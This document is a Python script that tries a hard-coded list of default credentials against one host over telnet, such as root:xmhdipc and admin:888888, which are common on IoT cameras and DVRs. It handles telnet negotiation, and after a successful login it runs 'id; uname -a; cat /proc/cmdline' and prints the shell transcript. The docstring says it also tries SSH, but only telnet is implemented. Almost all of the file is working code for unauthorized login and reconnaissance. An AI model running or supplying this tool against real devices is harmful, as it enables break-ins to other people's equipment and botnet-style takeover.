#!/usr/bin/env python3
"""Try telnet/SSH default creds on one host and dump shell recon if a login sticks."""
import re
import socket
import sys
import time

CREDS = [("admin", "admin"), ("root", "xmhdipc"), ("admin", ""), ("admin", "12345"),
         ("root", "pass"), ("root", "root"), ("admin", "password"), ("admin", "888888"),
         ("root", ""), ("admin", "admin123"), ("default", "default")]
IAC = re.compile(rb"\xff[\xfb-\xfe].|[\xff]")


def clean(b):
    return IAC.sub(b"", b).decode("utf-8", "replace")


def read_until(s, pat, t=4.0):
    s.settimeout(t)
    buf = b""
    end = time.time() + t
    while time.time() < end:
        try:
            chunk = s.recv(1024)
        except socket.timeout:
            break
        if not chunk:
            break
        buf += chunk
        reply = b""
        i = 0
        while i < len(chunk):
            if chunk[i] == 255 and i + 1 < len(chunk):
                cmd = chunk[i + 1]
                if cmd in (251, 252) and i + 2 < len(chunk):
                    reply += bytes([255, 253 if cmd == 251 else 254, chunk[i + 2]])
                elif cmd in (253, 254) and i + 2 < len(chunk):
                    reply += bytes([255, 251 if cmd == 253 else 252, chunk[i + 2]])
                i += 3
            else:
                i += 1
        if reply:
            s.sendall(reply)
        if re.search(pat, clean(buf), re.I) and b"\xff\xfd" not in chunk.rstrip():
            break
    return clean(buf)


def telnet_login(ip, user, pw):
    s = socket.create_connection((ip, 23), 6)
    banner = read_until(s, r"login:|username:|\\$", 6)
    if not re.search(r"login:|username:", banner, re.I):
        s.sendall(b"\r\n")
        banner += read_until(s, r"login:|username:", 4)
    if not re.search(r"login:|username:", banner, re.I):
        s.close()
        return None, banner
    s.sendall(user.encode() + b"\r\n")
    read_until(s, r"assword:", 4)
    s.sendall(pw.encode() + b"\r\n")
    out = read_until(s, r"[$#/]>? ?$", 5)
    if re.search(r"Password:|Login incorrect|incorrect|failed", out, re.I) and "#" not in out and "$" not in out:
        s.close()
        return None, out
    s.sendall(b"id; uname -a; cat /proc/cmdline\r\n")
    ident = read_until(s, r"\n", 6)
    s.close()
    return out + ident, banner


def main(ip):
    for user, pw in CREDS:
        try:
            res, banner = telnet_login(ip, user, pw)
        except Exception as e:
            print(f"{user}:{pw} -> {type(e).__name__}")
            continue
        tail = " ".join(res.split())[-120:] if res else banner.strip()[:120]
        ok = res and ("uid=" in res or "Linux" in res)
        print(f"{'HIT ' if ok else '    '}{user}:{pw:<10} {tail}")
        if ok:
            print("\n--- full transcript ---\n", res)
            return


if __name__ == "__main__":
    main(sys.argv[1])
